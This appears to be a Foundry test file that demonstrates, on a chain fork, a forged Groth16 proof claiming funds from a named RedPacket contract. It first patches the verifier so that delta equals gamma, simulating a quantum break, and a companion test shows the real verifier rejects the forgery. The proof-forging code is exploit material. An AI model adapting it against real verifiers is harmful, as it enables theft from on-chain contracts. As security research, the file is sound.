// SPDX-License-Identifier: CC0-1.0
pragma solidity ^0.8.20;

interface Vm {
    function createSelectFork(string calldata, uint256) external returns (uint256);
    function envString(string calldata) external returns (string memory);
    function deal(address, uint256) external;
    function prank(address) external;
    function etch(address, bytes calldata) external;
}

interface IRedPacket {
    function create(address token, uint256 amount, uint32 total, uint8 bonusType, uint256 passcodeHash, address condition)
        external payable returns (uint256);
    function open(uint256 id, uint256[] calldata proof) external returns (uint256);
}

/// A forged BN254 proof takes a new packet of RedPacket 0xfe666798.
/// The one change is to the verifier: its delta point is set to its gamma point, so that this test knows the relation
/// between them that a quantum computer would compute for the real points. All of the contract's code runs.
contract RedPacketTest {
    Vm constant vm = Vm(0x7109709ECfa91a80626fF3989D68f67F5b1DD12D);
    IRedPacket constant P = IRedPacket(0xFe6667986f58F2F7ed1e7C17Cee3951d8ABb717f);
    address constant ETH = 0xEeeeeEeeeEeEeeEeEeEeeEEEeeeeEeeeeeeeEEeE;
    address constant CREATOR = address(0xC0FFEE);
    address constant FORGER = address(0xBAD);
    uint256 constant Q = 21888242871839275222246405745257275088696311157297823662689037894645226208583;
    uint256 constant HASH = 12345; // the hash of a passcode the forger does not know

    function setUp() public {
        vm.createSelectFork(vm.envString("RPC"), 26588000);
        vm.deal(CREATOR, 1 ether);
    }

    function test_forged_proof_takes_a_new_packet() public {
        uint256 id = fund();
        knowDelta();
        uint256 before = FORGER.balance;
        uint256[] memory proof = forge(FORGER);
        vm.prank(FORGER);
        uint256 bonus = P.open(id, proof);
        require(bonus == 1 ether && FORGER.balance - before == 1 ether, "not paid");
    }

    function test_same_proof_is_refused_by_the_real_verifier() public {
        uint256 id = fund();
        uint256[] memory proof = forge(FORGER);
        vm.prank(FORGER);
        (bool ok, bytes memory why) = address(P).call(abi.encodeCall(P.open, (id, proof)));
        require(!ok && keccak256(why) == keccak256(abi.encodeWithSignature("Error(string)", "Failed verify proof")), "accepted");
    }

    function test_proof_is_bound_to_its_sender() public {
        uint256 id = fund();
        knowDelta();
        uint256[] memory proof = forge(FORGER);
        vm.prank(address(0xDEAD));
        (bool ok, bytes memory why) = address(P).call(abi.encodeCall(P.open, (id, proof)));
        require(!ok && keccak256(why) == keccak256(abi.encodeWithSignature("Error(string)", "Failed verify proof")), "accepted");
    }

    /// Anyone can create a packet: this account has no role.
    function fund() internal returns (uint256) {
        vm.prank(CREATOR);
        return P.create{value: 1 ether}(ETH, 1 ether, 1, 0, HASH, address(0));
    }

    function knowDelta() internal {
        bytes memory c = address(P).code;
        swap(c, 7024081293933696488800804368608567667197226881392968484241743337812315023532, 11559732032986387107991004021392285783925812861821192530917403151452391805634);
        swap(c, 8677163987183672998032331682924663655351215203679547276996855426248055398820, 10857046999023057135944570762232829481370756359578518086990519993285655852781);
        swap(c, 10153921246079363798608613600955265570542652151647269222070888469983525558066, 4082367875863433681332203403145435568316851327593401208105741076214120093531);
        swap(c, 4816154020047189216482005806957324654388976802458426234932415791172028054616, 8495653923123431417604973247489272438418190587263600148770280649306958101930);
        vm.etch(address(P), c);
    }

    function swap(bytes memory c, uint256 a, uint256 b) internal pure {
        uint256 n;
        for (uint256 i = 32; i <= c.length; i++) {
            uint256 w;
            assembly { w := mload(add(c, i)) }
            if (w == a) {
                assembly { mstore(add(c, i), b) }
                n++;
            }
        }
        require(n == 1, "constant not found once");
    }

    /// With delta = gamma: A = alpha, B = beta, C = -(IC0 + HASH*IC1 + sender*IC2) satisfies the pairing equation.
    function forge(address sender) internal view returns (uint256[] memory p) {
        (uint256 x, uint256 y) = mul(2088576503190563006168199374141453793022471184804421200857469911567539636262, 10970339372496663544052646533030605836768222756717101115895149225847750994588, HASH);
        (uint256 u, uint256 v) = mul(1200457355317277298930118615522258520928221563287527594721553147935539682191, 1681014568593423139080903646480161042117605365947883451911497198693460733470, uint160(sender));
        (x, y) = add(x, y, u, v);
        (x, y) = add(x, y, 8949945788860295556724008467997000467455171486043514934013198964041891228104, 21160277973860714782311522725353944167264291920915587031272433258400445932588);
        p = new uint256[](8);
        p[0] = 8663430528919724182981788865865010948186177570223978762595839044144614022513;
        p[1] = 14387302013103887413274660975660092490739030609250501072442463616826239350418;
        p[2] = 7917086384559104845514377507342092962922276396848713136790446653133709534987;
        p[3] = 5864467146609437310613044701665877412175654665526418962655977388965502528738;
        p[4] = 6931269747505395302982111054867896738673267401267538355305215391771594670138;
        p[5] = 16796460343396909097487880466305425585274103121034951694156605556244634572246;
        p[6] = x;
        p[7] = Q - y;
    }

    function mul(uint256 x, uint256 y, uint256 s) internal view returns (uint256, uint256) {
        (bool ok, bytes memory r) = address(7).staticcall(abi.encode(x, y, s));
        require(ok);
        return abi.decode(r, (uint256, uint256));
    }

    function add(uint256 a, uint256 b, uint256 x, uint256 y) internal view returns (uint256, uint256) {
        (bool ok, bytes memory r) = address(6).staticcall(abi.encode(a, b, x, y));
        require(ok);
        return abi.decode(r, (uint256, uint256));
    }

    receive() external payable {}
}
